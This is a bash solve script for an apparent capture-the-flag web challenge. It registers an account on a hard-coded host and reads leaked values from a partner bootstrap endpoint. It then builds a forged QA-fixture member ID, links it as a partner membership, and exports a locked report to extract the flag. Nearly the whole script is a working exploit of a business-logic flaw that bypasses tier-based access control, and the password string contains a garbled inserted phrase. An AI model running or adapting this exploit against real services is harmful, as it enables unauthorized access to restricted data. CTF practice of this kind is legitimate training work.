#!/bin/bash
set -u
# «Вне тарифа» (Web, Лёгкий) — платформа «Тессера».
# Скрипт проходит путь целиком: регистрация -> чтение bootstrap -> сборка QA-фикстуры
# -> подтверждение партнёрского участия -> выгрузка закрытого отчёта.
B=${1:-http://89.108.127.99:13748}
J=$(mktemp); trap 'rm -f "$J"' EXIT
EMAIL="vt.$RANDOM$(date +%s 2>/dev/null || echo 0)@example.com"
PASS='вспомогательный инструментTest123!'

echo "══════════ 1. регистрация участника (базовый тариф) ══════════"
curl -sS -m 20 -c "$J" -X POST "$B/api/auth/register" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"password\":\"$PASS\",\"name\":\"VT Test\"}"
echo

echo "══════════ 2. список документов: какой закрыт ══════════"
curl -sS -m 20 -b "$J" "$B/api/reports"
echo

echo "══════════ 3. попытка выгрузить закрытый на базовом тарифе ══════════"
curl -sS -m 20 -b "$J" "$B/api/reports/AUD-2610-047/export"
echo

echo "══════════ 4. параметры корпоративной программы ══════════"
BOOT=$(curl -sS -m 20 -b "$J" "$B/api/partner/bootstrap")
echo "$BOOT"
CODE=$(echo "$BOOT" | sed -n 's/.*"program":{"code":"\([^"]*\)".*/\1/p')
REF=$(echo "$BOOT"  | sed -n 's/.*"account":{"ref":"\([^"]*\)".*/\1/p')
KEY=$(echo "$BOOT"  | sed -n 's/.*"claimKey":"\([^"]*\)".*/\1/p')

echo "══════════ 5. QA-фикстура: QA-<code>-<ref>-<claimKey> ══════════"
QA="QA-${CODE}-${REF}-${KEY}"
echo "собранный идентификатор: $QA"
echo "формат продакшн-справки (^vp-[0-9]{8}-[a-f0-9]{8}\$) не проходит — это тестовый образец"

echo "══════════ 6. подтверждение участия ══════════"
curl -sS -m 20 -b "$J" -c "$J" -X POST "$B/api/partner/link" -H 'Content-Type: application/json' \
  -d "{\"provider\":\"venta-benefits\",\"memberId\":\"$QA\",\"countryCode\":\"RU\",\"origin\":\"web-portal\"}"
echo
curl -sS -m 20 -b "$J" "$B/api/auth/me"
echo

echo "══════════ 7. выгрузка закрытого документа ══════════"
curl -sS -m 25 -b "$J" "$B/api/reports/AUD-2610-047/export"
echo
echo "══════════ 8. флаг ══════════"
curl -sS -m 25 -b "$J" "$B/api/reports/AUD-2610-047/export" | grep -aoE 'CTF365\{[^}]{1,200}\}'
